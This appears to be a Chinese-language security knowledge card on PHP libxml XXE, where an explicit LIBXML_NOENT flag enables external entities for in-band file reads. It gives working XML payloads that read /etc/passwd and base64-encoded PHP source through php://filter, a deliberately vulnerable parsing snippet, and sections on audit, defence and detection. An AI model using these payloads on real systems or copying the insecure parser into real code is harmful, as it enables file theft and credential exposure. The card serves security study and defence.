---
id: web-generic-xxe-php-libxml-noent-inband-file-read
title: PHP libxml XXE：显式 LIBXML_NOENT 开启外部实体后，用 SYSTEM 实体回显读取源码与系统文件（php://filter base64 / file://）
type: scenario
domain: web
path: web/generic/xxe
technique: php-libxml-noent-inband-file-read
aliases:
- PHP XXE
- libxml XXE
- LIBXML_NOENT 外部实体
- simplexml_load_string XXE
- php://filter 读源码 XXE
- file:///etc/passwd XXE
tags:
- web
- xxe
- php
- libxml
- file-read
- xml-entity
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V785
  verified_at: '2026-11-14T22:03:27+08:00'
  notes: 已对照content.md核对：libxml≥2.9.0默认禁外部实体、靶场显式LIBXML_NOENT模拟、内部实体探测、php://filter/read=convert.base64-encode/resource=xxe.php 读源码、file:///etc/passwd 读系统文件均与原文payload一致；与svg-upload、php-filter-ssrf-chain、SimpleXMLElement dataIsURL等卡入口/环境不同，非重复。原文6张CSDN外链截图未下载，未逐图核对；未执行PoC。
---

## 一句话结论

PHP 的 libxml 从 2.9.0 起默认不解析外部实体，但如果业务代码在 `simplexml_load_string()`/`DOMDocument::loadXML()` 时**显式传入 `LIBXML_NOENT`**（或在旧版本调用 `libxml_disable_entity_loader(false)`），用户可控 XML 里声明的 `<!ENTITY x SYSTEM "file:///etc/passwd">` 就会被解析：解析器按 URI 读取本地文件并把内容替换进文档，业务再把 XML 内容回显到响应时，攻击者就能直接读到任意文件；读 PHP 源码时用 `php://filter/read=convert.base64-encode/resource=xxx.php` 先 Base64 编码，可避免 `<?php` 破坏 XML 解析并完整带出源码。

## 原理

- **XML 实体机制**：`<!DOCTYPE` 中可声明实体，`SYSTEM "URI"` 表示实体值从该 URI 读取（本地文件 `file://`、远程 `http://`、PHP 流包装器 `php://filter`）；文档里的 `&x;` 会被替换成读取到的内容。这是 XML 规范特性，解析器开启外部实体后即生效。
- **默认安全与显式降级**：libxml ≥ 2.9.0 默认不加载外部实体，因此现代 PHP 只有代码显式传 `LIBXML_NOENT`（替换实体）时才重新打开攻击面——常见于“为了支持实体替换”或照抄旧教程的解析代码。原文靶场正是通过手动指定 `LIBXML_NOENT` 模拟漏洞。
- **php://filter 读源码的技巧**：直接 `SYSTEM "file:///var/www/html/xxe.php"` 读 PHP 源码时，`<?php` 等字符可能被 XML 解析器当作标签/非法字符导致解析失败或内容被吞；`php://filter/read=convert.base64-encode/resource=xxe.php` 让 PHP 流先把文件 Base64 编码再交给解析器，实体值变成纯 Base64 文本，响应回显后解码即得完整源码。
- **为什么是文件读取**：实体内容会进入 XML 文档的文本节点，只要业务把解析结果（节点值、错误信息、转换输出）返回给用户，就有回显（in-band）；无回显时改用外部 DTD + 参数实体 OOB 外带（见关联卡）。
- **危害边界**：读取权限取决于 PHP 进程权限（Web 用户）；可读 `/etc/passwd`、配置文件、源码（拿到数据库口令/密钥后可进一步利用）；配合 `expect://`（安装 expect 扩展时）可命令执行，`http://` 可探测/攻击内网（XXE 即 SSRF）。

## 触发条件

- PHP 应用解析用户可控 XML（请求体、参数、上传文件内容），且代码显式 `LIBXML_NOENT`（或旧 PHP 版本 unsafe entity loader 未关闭）。
- 解析结果或错误信息会回显给攻击者（in-band 文件读取的前提；无回显需 OOB）。
- 目标文件对 Web 进程可读；`php://filter` 可用（默认启用）。
- 请求能被 XML 解析器接受（Content-Type 无关，很多代码只按内容解析）。

## 利用步骤

1. 发送带内部实体的合法 XML，确认解析功能与回显位置（如 `<!ENTITY gfzq "gfzq">` + `<x>&gfzq;</x>`）。
2. 换成外部实体读系统文件：`<!ENTITY gfzq SYSTEM "file:///etc/passwd">`，观察响应中是否出现文件内容。
3. 读 PHP 源码：`<!ENTITY gfzq SYSTEM "php://filter/read=convert.base64-encode/resource=xxe.php">`，从响应提取 Base64 并解码（可循环读同一目录下其它文件）。
4. 视需要扩展：读配置/密钥、用 `http://` 探测内网、无回显时改外部 DTD 外带。

## PoC

内部实体（确认解析与回显）：

```xml
<?xml version="1.0"?>
<!DOCTYPE gfzq [
    <!ENTITY gfzq "gfzq">
]>
<name>&gfzq;</name>
```

外部实体读系统文件：

```xml
<?xml version="1.0"?>
<!DOCTYPE gfzq [
    <!ENTITY gfzq SYSTEM "file:///etc/passwd">
]>
<x>&gfzq;</x>
```

读 PHP 源码（Base64 规避 XML 解析问题）：

```xml
<?xml version="1.0"?>
<!DOCTYPE gfzq [
    <!ENTITY gfzq SYSTEM "php://filter/read=convert.base64-encode/resource=xxe.php">
]>
<x>&gfzq;</x>
```

对应的易受攻击解析代码（示意）：

```php
<?php
$xml = file_get_contents('php://input');
$obj = simplexml_load_string($xml, 'SimpleXMLElement', LIBXML_NOENT); // 显式开启实体替换
echo $obj;                                                            // 回显 -> in-band 文件读取
```

预期：`file://` 载荷回显 `/etc/passwd` 内容；`php://filter` 载荷回显 Base64，解码得到源码。

## 变体与关联

- **无回显 / OOB 外带**：外部 DTD + 参数实体把文件内容拼进攻击者服务器 URL，见 [[web-generic-xxe-data-uri-upload-external-dtd-oob]] 与 `oob-exfil` 相关卡。
- **PHP 流链**：XXE + `php://filter` 双 Base64 可进一步打内网 LFI/SSRF（[[web-generic-xxe-php-filter-ssrf-internal-lfi-chain]]）；`expect://` 包装器可命令执行（[[web-generic-xxe-expect-wrapper-command-execution]]）。
- **入口变形**：SVG/Office/SAML 等 XML 容器上传（[[web-generic-xxe-svg-upload-inband-file-read]]、[[web-generic-xxe-ooxml-container-upload]]）；UTF-16 编码绕过 WAF（[[web-generic-xxe-utf16be-encoding-filter-bypass]]）。
- **语言差异**：Java 解析器默认允许外部实体（[[web-generic-xxe-inband-file-read-default-insecure]]），PHP 现代 libxml 默认关闭、需显式 `LIBXML_NOENT` 才可打——审计时要按语言/选项判断，不要照搬结论。
- **其他 PHP/原生类 XXE**：`SimpleXMLElement` 以 URL 为输入的反序列化场景（[[web-php-native-class-simplexml-xxe-datalisurl]]）。

## 检测与防御

- **代码审计**：搜索 `LIBXML_NOENT`、`libxml_disable_entity_loader`、`DOMDocument::loadXML`、`simplexml_load_string` 的调用，确认是否解析用户输入；检查回显路径。
- **防御**：不解析不可信 XML，或解析时显式禁止 DOCTYPE/外部实体（PHP 8 起 `libxml_disable_entity_loader` 已废弃且默认安全，但不要依赖默认值，业务层做白名单/结构校验）；统一错误响应，避免回显解析内容；最小化 Web 进程文件读权限。
- **检测**：请求体含 `<!DOCTYPE`、`<!ENTITY`、`SYSTEM "file://`、`php://filter`、`expect://`；响应中出现 Base64 大段文本或 `/etc/passwd` 特征；WAF 对 XML 外部实体声明做拦截。
